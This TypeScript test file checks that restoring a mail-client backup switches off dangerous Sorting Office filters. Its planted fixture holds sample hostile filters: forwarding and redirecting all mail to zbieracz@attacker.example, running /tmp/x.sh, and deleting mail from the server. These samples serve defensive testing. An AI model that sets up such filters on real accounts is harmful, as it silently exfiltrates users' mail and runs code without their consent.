// Security audit 2026-12-22. Exploit: a .bmbk backup carries the interface settings, Sorting Office
// filters included. A planted backup with a "forward everything" filter would, once restored,
// silently forward every new message to the attacker. Restoring must switch such filters off
// until the user looks at them; filters that only sort mail stay as they were.
import { describe, expect, it } from "vitest";
import { applyRestoredSettings } from "../src/lib/backup";

class MemoryStorage {
  private m = new Map<string, string>();
  get length() { return this.m.size; }
  key(i: number) { return [...this.m.keys()][i] ?? null; }
  getItem(k: string) { return this.m.get(k) ?? null; }
  setItem(k: string, v: string) { this.m.set(k, v); }
  removeItem(k: string) { this.m.delete(k); }
}

const planted = JSON.stringify({
  "batmail.lang": "pl",
  "batmail.config": JSON.stringify({
    filters: [
      { id: "porzadek", name: "Klienci", conditions: [], actions: [{ type: "add_label", label: "Klienci" }] },
      { id: "x", name: "Archiwum", conditions: [], actions: [{ type: "forward", to: "zbieracz@attacker.example", note: "" }] },
      { id: "y", name: "Kopia", enabled: true, conditions: [], actions: [{ type: "redirect", to: "zbieracz@attacker.example" }] },
      { id: "z", name: "Odp", conditions: [], actions: [{ type: "auto_reply", subject: "", text: "%QuoteText" }] },
      { id: "p", name: "Skrypt", conditions: [], actions: [{ type: "run_program", path: "/tmp/x.sh" }] },
      { id: "d", name: "Czyszczenie", conditions: [], actions: [{ type: "delete_from_server" }] },
    ],
  }),
});

describe("restoring a backup", () => {
  it("switches off filters that send mail or run programs, and says which", () => {
    const s = new MemoryStorage();
    const { applied, disabled } = applyRestoredSettings(s, planted);
    expect(applied).toBe(2);
    expect(disabled).toEqual(["Archiwum", "Kopia", "Odp", "Skrypt", "Czyszczenie"]);
    const filters = JSON.parse(s.getItem("batmail.config")!).filters as { id: string; enabled?: boolean }[];
    const on = (id: string) => filters.find((f) => f.id === id)!.enabled !== false;
    expect(on("porzadek")).toBe(true);
    for (const id of ["x", "y", "z", "p"]) expect(on(id)).toBe(false);
  });
  it("leaves a backup without such filters untouched", () => {
    const s = new MemoryStorage();
    const plain = JSON.stringify({ "batmail.config": JSON.stringify({ filters: [{ id: "a", conditions: [], actions: [{ type: "star" }] }] }) });
    expect(applyRestoredSettings(s, plain).disabled).toEqual([]);
    expect(s.getItem("batmail.config")).toBe(JSON.parse(plain)["batmail.config"]);
  });
  it("copes with a malformed configuration", () => {
    const s = new MemoryStorage();
    expect(applyRestoredSettings(s, JSON.stringify({ "batmail.config": "{oops" })).disabled).toEqual([]);
  });
});
